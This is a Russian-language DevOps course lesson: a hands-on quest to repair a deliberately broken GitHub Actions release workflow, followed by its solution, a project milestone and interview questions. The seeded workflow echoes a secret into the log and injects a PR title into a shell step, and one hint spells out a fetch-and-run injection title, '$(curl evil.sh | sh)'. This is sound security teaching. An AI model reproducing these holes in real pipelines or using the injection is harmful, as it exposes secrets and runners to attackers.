# 8. Квест-инцидент «Пайплайн зелёный, а релиза нет»

<span class="dp-chip">⏱ 4 ч</span> <span class="dp-chip">🚨 квест · +100 XP</span> <span class="dp-chip">💸 0 ₽, WSL2</span>

!!! danger "Пятница, 18:05. Сообщение от тимлида"
    «Стажёр собрал workflow для релиза. Тесты зелёные, а образа в GHCR нет и деплой ни разу не запускался. А ещё безопасники пишут, что в логах светится deploy hook, и что заголовок PR может выполнить код на раннере. Разберись до понедельника.» Задачи: workflow без ошибок actionlint, образ публикуется, деплой запускается из `main`, секреты и данные PR не попадают в shell и лог.

## Подготовка (3 мин)

Нужны git и actionlint ([урок 2](02-github-actions.md)). GitHub и облако не нужны: всё проверяется локально.

```bash
# Квест M7: «Пайплайн зелёный, а релиза нет». Нужны git и actionlint (урок 2), облако и GitHub не нужны.
rm -rf ~/quest-m7 && mkdir -p ~/quest-m7/.github/workflows && cd ~/quest-m7 && git init -q
cat > .github/workflows/ci.yml <<'YML'
name: CI
on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - name: PR title
        run: echo "Проверяем PR ${{ github.event.pull_request.title }}"
      - run: python3 -m unittest discover -s tests

  image:
    needs: tset
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - uses: docker/build-push-action@v7
        with:
          push: true
          tags: ghcr.io/${{ github.repository }}:sha-${{ github.sha }}

  deploy:
    needs: image
    if: github.ref == 'main'
    runs-on: ubuntu-latest
    steps:
      - name: Render deploy hook
        run: |
          echo "Вызываем ${{ secrets.RENDER_DEPLOY_HOOK }}"
          curl -fsS -X POST "${{ secrets.RENDER_DEPLOY_HOOK }}"
YML
cat > .quest-check <<'SH'
#!/usr/bin/env bash
cd ~/quest-m7 || exit 1; fail=0; ok() { echo "✅ $1"; }; bad() { echo "❌ $1"; fail=1; }
f=.github/workflows/ci.yml
if out=$(actionlint -no-color "$f" 2>&1); then ok "actionlint без ошибок"; else bad "actionlint: $(head -1 <<<"$out")"; fi
job() { awk -v j="  $1:" '$0==j{p=1;next} p&&/^  [a-z]/{exit} p' "$f"; }
job image | grep -qE 'packages: *write' && ok "у job image есть packages: write" || bad "job image не сможет отправить образ в GHCR (нет прав)"
job deploy | grep -qE "github\.ref *== *'refs/heads/main'" && ok "deploy запускается для main" || bad "условие deploy никогда не выполнится"
grep -nE 'echo .*secrets\.' "$f" >/dev/null && bad "секрет выводится в лог через echo" || ok "секреты не печатаются"
grep -nE 'run:.*\$\{\{ *github\.event\.' "$f" >/dev/null && bad "данные PR подставляются прямо в run (инъекция)" || ok "нет подстановки github.event в run"
((fail)) && echo "Ещё не всё 🙂" || echo "🎉 Пайплайн чинится и релизится. Квест пройден!"
exit $fail
SH
chmod +x .quest-check
echo "Готово: cd ~/quest-m7 && actionlint   Проверка: ~/quest-m7/.quest-check"
```

```bash
cd ~/quest-m7
actionlint                    # что видит линтер?
~/quest-m7/.quest-check
```

## Подсказки

??? tip "Подсказка 1: образ не собирается"
    Что ответил actionlint про `needs`? А когда опечатку исправите: какие права у `GITHUB_TOKEN` в этом workflow и хватит ли их для `docker push` в ghcr.io? Урок 3.

??? tip "Подсказка 2: деплой никогда не запускается"
    Что лежит в `github.ref` при push в main? Сравните с `github.ref_name`. Урок 2.

??? tip "Подсказка 3: безопасность"
    `${{ }}` подставляется в текст скрипта **до** запуска shell. Что будет, если назвать PR `$(curl evil.sh | sh)`? Как передать значение через `env:`? Урок 4.

??? success "Разбор (откройте после попытки)"
    ```yaml
      test:
        steps:
          - uses: actions/checkout@v7
          - name: PR title
            env:
              TITLE: ${{ github.event.pull_request.title }}
            run: echo "Проверяем PR $TITLE"
          - run: python3 -m unittest discover -s tests

      image:
        needs: test                         # была опечатка tset
        if: github.event_name == 'push'     # из PR в реестр не публикуем
        runs-on: ubuntu-latest
        permissions:
          contents: read
          packages: write                   # без этого push в GHCR — 403
        # steps без изменений

      deploy:
        needs: image
        if: github.ref == 'refs/heads/main'  # в github.ref полное имя
        runs-on: ubuntu-latest
        steps:
          - name: Render deploy hook
            env:
              HOOK: ${{ secrets.RENDER_DEPLOY_HOOK }}
            run: curl -fsS -o /dev/null -X POST "$HOOK"
    ```

    ```bash
    ~/quest-m7/.quest-check     # 🎉 Пайплайн чинится и релизится
    ```

    Почему так: зелёный тест не значит рабочий релиз. Джоб `image` ссылался на несуществующий `tset`, и GitHub отклонил бы весь workflow. Права `GITHUB_TOKEN` сужены до `contents: read` — образ не мог уйти в реестр. Условие `github.ref == 'main'` всегда ложно, поэтому деплой молча пропускался: пропущенный джоб не красный. `echo` секрета и подстановка заголовка PR в `run:` — две классические дыры: GitHub маскирует только точное значение секрета, а `${{ }}` в скрипте — это инъекция кода. Профилактика: actionlint в pre-commit и в CI, явные `permissions` на каждый джоб, проверка «деплой реально был» в чек-листе релиза.

<div class="dp-done" data-id="m7-quest" data-xp="100" data-label="Квест «Пайплайн зелёный, а релиза нет» пройден"></div>

## 🏁 Веха проекта M7

!!! success "Что сделать в своём репозитории DevOps-MyPath"
    1. `.github/workflows/ci.yml`: джобы `lint` (actionlint, yamllint, `check_headers.py`), `build` (проверки контента, `mkdocs build --strict`), `image` (buildx с кэшем, smoke-тест, trivy, публикация в GHCR по тегу `v*`). Сторонние actions закреплены по SHA, `permissions` минимальные. Эталон — [CI репозитория курса](https://github.com/arsjulvorob8888/devops-path/blob/main/.github/workflows/ci.yml).
    2. `.gitlab-ci.yml` и свой раннер в Docker: пайплайн в GitLab зелёный (урок 5–6).
    3. Заголовки безопасности в `render.yaml` и `nginx/site.conf`, CSP проверена в браузере, `curl -sI` показывает их на проде (урок 7).
    4. Бейдж CI в README: `![CI](https://github.com/<логин>/DevOps-MyPath/actions/workflows/ci.yml/badge.svg)`.
    5. Тег `v0.7.0` → образ `ghcr.io/<логин>/devops-path:0.7.0` опубликован пайплайном, а не руками. Запись в CHANGELOG.

<div class="dp-done" data-id="m7-milestone" data-xp="100" data-label="Веха M7: пайплайн lint → тесты → образ → деплой"></div>

## Постмортем (15 мин)

`notes/postmortem-m7.md`: почему пропущенный джоб выглядел как успех, какие проверки поймали бы каждую из пяти ошибок раньше, что добавить в шаблон workflow команды.

## Уборка

```bash
rm -rf ~/quest-m7
```

## Итоговый квиз модуля

<div class="dp-quiz" data-quiz="m7-08"></div>

## На собеседовании

??? question "Как откатить релиз?"
    **Хороший ответ.** Зависит от платформы, но принцип один: вернуть прошлую проверенную версию быстрее, чем чинить вперёд. Kubernetes — `kubectl rollout undo` или прошлый тег образа через Helm (`helm rollback`). Render — Rollback к прошлому деплою. Для этого образы версионированы и неизменяемы, а деплой ссылается на digest. Потом — fix-коммит, возврат автодеплоя, постмортем. Базу откатываем только если миграции обратно совместимы, иначе — восстановление из бэкапа.

??? question "Постмортем: почему тесты не поймали проблему?"
    **Хороший ответ.** Разбираю без поиска виноватых: какие проверки были, что именно они проверяли и почему не покрыли этот случай. В квесте: тесты проверяли код, но не сам workflow — нужен линтер workflow. Пропущенный джоб не считался ошибкой — нужна проверка «деплой выполнен» (статус environment, curl версии на проде). Итог — конкретные действия с владельцами и сроками: actionlint в CI, smoke-тест после деплоя, алерт, если версия на проде не совпадает с последним тегом.

<div class="dp-done" data-id="m7-08"></div>

**Источники:** [GitHub: Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use), [actionlint](https://github.com/rhysd/actionlint), [GitHub: Workflow syntax — permissions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax), [Google SRE Book: Postmortem Culture](https://sre.google/sre-book/postmortem-culture/).
